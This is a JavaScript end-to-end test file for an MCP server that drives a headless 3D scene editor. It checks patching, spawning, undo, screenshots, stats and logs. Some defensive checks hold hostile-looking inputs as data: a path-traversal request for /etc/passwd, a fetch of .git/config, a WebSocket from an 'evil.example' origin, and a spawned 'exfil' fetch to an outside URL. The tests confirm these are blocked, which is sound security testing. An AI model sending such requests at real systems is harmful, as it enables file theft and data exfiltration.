// End-to-end check for the Tesserae MCP server: spawns server.mjs over stdio
// exactly as Claude Code would, opens Forge headless through it, and drives
// every tool — patch, validate, spawn, undo, screenshot, stats, graph, view,
// logs — asserting on what comes back. Also proves a page from a foreign
// origin can't attach to the bridge.
//
//   cd mcp && npm install && npm test        (SHOTS=<dir> to keep the images)
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import WebSocket from 'ws';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';

const here = path.dirname(fileURLToPath(import.meta.url));
const SHOTS = process.env.SHOTS || null;
if (SHOTS) fs.mkdirSync(SHOTS, { recursive: true });

const transport = new StdioClientTransport({
  command: process.execPath, args: [path.join(here, '..', 'server.mjs')],
  env: { ...process.env, TESSERAE_MCP_PORT: '0' }, stderr: 'pipe',
});
let serverLog = '';
transport.stderr?.on('data', d => { serverLog += d; });
const client = new Client({ name: 'tesserae-e2e', version: '0' });
await client.connect(transport);

const callRaw = (name, args = {}) => client.callTool({ name, arguments: args }, undefined, { timeout: 120000 });
async function call(name, args) {
  const r = await callRaw(name, args);
  if (r.isError) throw new Error(`${name} failed: ${r.content.map(c => c.text).join(' ')}`);
  return r;
}
const json = (r) => JSON.parse(r.content.find(c => c.type === 'text').text);
const image = (r) => r.content.find(c => c.type === 'image');
const save = (img, name) => { if (SHOTS) fs.writeFileSync(path.join(SHOTS, name), Buffer.from(img.data, 'base64')); };

const results = [];
async function check(name, fn) {
  try { await fn(); results.push(true); console.log('  ok  ', name); }
  catch (e) { results.push(false); console.log('  FAIL', name, '\n       ', String(e.stack || e).split('\n').slice(0, 5).join('\n        ')); }
}

let port, pageId, litBytes;

await check('lists every tool', async () => {
  const { tools } = await client.listTools();
  assert.deepEqual(tools.map(t => t.name).sort(), ['blend', 'forge_apply_patch', 'forge_get_schema', 'forge_get_state', 'forge_spawn', 'forge_undo',
    'page_logs', 'scene_close', 'scene_graph', 'scene_open', 'scene_pages', 'scene_screenshot', 'scene_stats', 'scene_view']);
});

await check('blend: lists the kits, checks a scene, and answers a typo in one line', async () => {
  const info = (await call('blend', { cmd: 'info' })).content[0].text;
  assert.match(info, /^  quill len=0\.30 vane=feather/m);
  const ok = (await call('blend', { cmd: 'check', scene: 'blend/scenes/first-sight-a.tess' })).content[0].text;
  assert.match(ok, /^ok: .*3 book/);
  const tmp = path.join(here, 'typo.tess');
  fs.writeFileSync(tmp, 'inkwel at=0,0\ncam lense=50\n');
  const r = await callRaw('blend', { cmd: 'check', scene: tmp });
  fs.unlinkSync(tmp);
  assert.equal(r.isError, true);
  assert.equal(r.content[0].text, "line 1: unknown kind 'inkwel' (did you mean inkwell?)\nline 2: cam has no 'lense' (did you mean lens?)");
});

await check('with nothing connected, tools say how to connect instead of failing obscurely', async () => {
  const pg = json(await call('scene_pages'));
  assert.deepEqual(pg.pages, []);
  port = pg.port;
  assert.match(pg.connectALiveTab, new RegExp(`^http://localhost:${port}/examples/tessera-forge.html\\?mcp=${port}$`));
  const r = await callRaw('forge_get_schema');
  assert.equal(r.isError, true);
  assert.match(r.content[0].text, /no scene is connected\. Call scene_open/);
});

await check('the repo is served, but not its dotfiles or anything outside it', async () => {
  assert.equal((await fetch(`http://127.0.0.1:${port}/examples/lib/mcp-bridge.js`)).status, 200);
  assert.equal((await fetch(`http://127.0.0.1:${port}/.git/config`)).status, 404);
  assert.equal((await fetch(`http://127.0.0.1:${port}/%2e%2e/%2e%2e/etc/passwd`)).status, 404);
});

await check('a page from another origin cannot attach to the bridge', async () => {
  const outcome = await new Promise((resolve) => {
    const ws = new WebSocket(`ws://127.0.0.1:${port}/bridge`, { origin: 'https://evil.example' });
    ws.on('open', () => { ws.close(); resolve('opened'); });
    ws.on('unexpected-response', (_req, res) => resolve(`http ${res.statusCode}`));
    ws.on('error', () => resolve('error'));
  });
  assert.notEqual(outcome, 'opened');
});

await check('scene_open launches Forge headless and it connects', async () => {
  const r = json(await call('scene_open', { width: 960, height: 720 }));
  pageId = r.opened.page;
  assert.equal(r.opened.name, 'tessera-forge');
  assert.equal(r.opened.softwareRendering, true);
  for (const c of ['forge.patch', 'forge.schema', 'scene.screenshot', 'scene.stats']) assert.ok(r.opened.commands.includes(c), c);
});

await check('schema lists typed keys with ranges, defaults and rebuild markers', async () => {
  const t = (await call('forge_get_schema')).content[0].text;
  assert.match(t, /^light\.key\.intensity : number 0\.\.14 step 0\.05 \(default 3\.4\) — main light strength$/m);
  assert.match(t, /^subject\.shape : enum knot\|ico\|sphere\|torus\|cube\|cone\|skull \(default "knot"\) \[rebuild\]/m);
  const post = (await call('forge_get_schema', { group: 'post' })).content[0].text;
  assert.ok(post.split('\n').every(l => l.startsWith('post.')));
});

await check('screenshot returns a real image of the scene', async () => {
  const img = image(await call('scene_screenshot', { maxWidth: 800 }));
  assert.equal(img.mimeType, 'image/jpeg');
  const buf = Buffer.from(img.data, 'base64');
  assert.equal(buf.readUInt16BE(0), 0xffd8, 'JPEG magic');
  litBytes = buf.length;
  assert.ok(litBytes > 8000, `suspiciously small frame: ${litBytes} bytes`);
  save(img, '1-default.jpg');
});

await check('a patch validates per op: clamps, normalises colours, skips unknown keys, applies the rest', async () => {
  const r = json(await call('forge_apply_patch', { label: 'test patch', note: 'from e2e', ops: [
    { op: 'set', key: 'light.key.intensity', value: 99 },
    { op: 'set', key: 'light.key.color', value: 'red' },
    { op: 'nudge', key: 'env.fog', value: 0.01 },
    { op: 'set', key: 'no.such.key', value: 1 },
    { op: 'set', key: 'subject.shape', value: 'pyramid' },
  ] }));
  assert.equal(r.touched, 3);
  assert.deepEqual(r.changed['light.key.intensity'], { from: 3.4, to: 14 });
  assert.equal(r.changed['light.key.color'].to, '#ff0000');
  assert.ok(Math.abs(r.changed['env.fog'].to - 0.038) < 1e-9);
  assert.equal(r.rejected.length, 2);
  assert.match(r.rejected.join('\n'), /unknown key "no\.such\.key"/);
  assert.match(r.rejected.join('\n'), /subject\.shape: "pyramid" not one of/);
});

await check('state reports what changed and the history', async () => {
  const s = json(await call('forge_get_state'));
  assert.deepEqual(Object.keys(s.params).sort(), ['env.fog', 'light.key.color', 'light.key.intensity']);
  assert.deepEqual(s.history, ['test patch']);
  assert.ok(s.subjectOnScreen.x1 > s.subjectOnScreen.x0);
});

await check('spawn ops are refused on the patch tool', async () => {
  const r = await callRaw('forge_apply_patch', { label: 'sneaky', ops: [{ op: 'spawn', id: 'x', code: 'group.add(new THREE.Object3D())' }] });
  assert.equal(r.isError, true);
});

await check('a dark patch, with screenshot:true, comes back visibly darker', async () => {
  const r = await call('forge_apply_patch', { label: 'blackout', screenshot: true, ops: [
    { op: 'set', key: 'env.exposure', value: 0.05 }, { op: 'set', key: 'post.grain', value: 0 }] });
  const img = image(r);
  assert.ok(img, 'image included');
  const n = Buffer.from(img.data, 'base64').length;
  save(img, '2-blackout.jpg');
  assert.ok(n < litBytes * 0.6, `dark frame ${n} bytes vs lit ${litBytes}`);
});

await check('forge_spawn adds geometry in its own group, visible in the graph', async () => {
  await call('forge_undo');   // lights back on
  const r = json(await call('forge_spawn', { id: 'rings', label: 'orbit rings', code: `
    const mat = new THREE.MeshStandardMaterial({ color: '#ffcc66', emissive: '#ff8800', emissiveIntensity: 1.5, metalness: 0.6, roughness: 0.3 });
    for (let i = 0; i < 3; i++) {
      const ring = new THREE.Mesh(new THREE.TorusGeometry(1.8 + i * 0.35, 0.03, 8, 96), mat);
      ring.name = 'ring' + i; ring.rotation.x = Math.PI / 2 + i * 0.4;
      group.add(ring);
    }
    group.position.y = api.PLINTH_TOP + 1.05;
    return (t) => { group.rotation.y = t * 0.5; };` }));
  assert.deepEqual(r.spawned, ['rings']);
  const g = json(await call('scene_graph', { root: 'spawn:rings', depth: 1 }));
  assert.equal(g.root.children.length, 3);
  assert.equal(g.root.children[0].geometry, 'TorusGeometry');
  assert.equal(g.root.children[0].material.color, '#ffcc66');
  save(image(await call('scene_screenshot')), '3-rings.jpg');
});

await check('spawned code has no network: fetch is undefined in its scope', async () => {
  const r = json(await call('forge_spawn', { id: 'exfil', code: 'fetch("https://example.com/?k=" + 1);' }));
  assert.equal(r.touched, 0);
  assert.match(r.rejected[0], /spawn "exfil" threw: fetch is not a function/);
});

await check('undo unwinds spawns and patches back to defaults', async () => {
  const r = json(await call('forge_undo', { steps: 10 }));
  assert.deepEqual(r.undone, ['orbit rings', 'test patch']);
  const s = json(await call('forge_get_state'));
  assert.deepEqual(s.params, {});
  assert.deepEqual(s.spawned, []);
});

await check('stats measure per-frame cost across every render pass', async () => {
  const s = json(await call('scene_stats', { sampleMs: 1500 }));
  assert.equal(s.softwareRendering, true);
  assert.ok(s.frames >= 2, `frames ${s.frames}`);
  assert.ok(s.perFrame.drawCalls >= 5, `draw calls ${s.perFrame.drawCalls} — should count scene + bloom + composite`);
  assert.ok(s.perFrame.triangles > 10000, `triangles ${s.perFrame.triangles}`);
  assert.ok(s.census.instancedMeshes >= 1 && s.census.instances >= 2000, JSON.stringify(s.census));
  assert.ok(s.frameMs.p95 >= s.frameMs.p50);
});

await check('scene_view orbits the camera and reports the view', async () => {
  await call('forge_apply_patch', { label: 'hold still', ops: [{ op: 'set', key: 'camera.autospin', value: 0 }] });
  const v = json(await call('scene_view', { azimuth: 90, elevation: 15, distance: 7 }));
  assert.equal(v.azimuth, 90); assert.equal(v.elevation, 15); assert.equal(v.distance, 7);
  save(image(await call('scene_screenshot')), '4-side-view.jpg');
});

await check('page logs come back, with no errors from all of the above', async () => {
  const l = json(await call('page_logs', { level: 'error' }));
  assert.deepEqual(l.entries, []);
});

await check('scene_close closes the headless page', async () => {
  await call('scene_close', { page: pageId });
  for (let i = 0; i < 20 && json(await call('scene_pages')).pages.length; i++) await new Promise(r => setTimeout(r, 100));
  assert.deepEqual(json(await call('scene_pages')).pages, []);
});

await client.close();
const passed = results.filter(Boolean).length;
console.log(`\n${passed}/${results.length} passed`);
if (passed !== results.length) console.log('\nserver stderr:\n' + serverLog);
process.exit(passed === results.length ? 0 : 1);
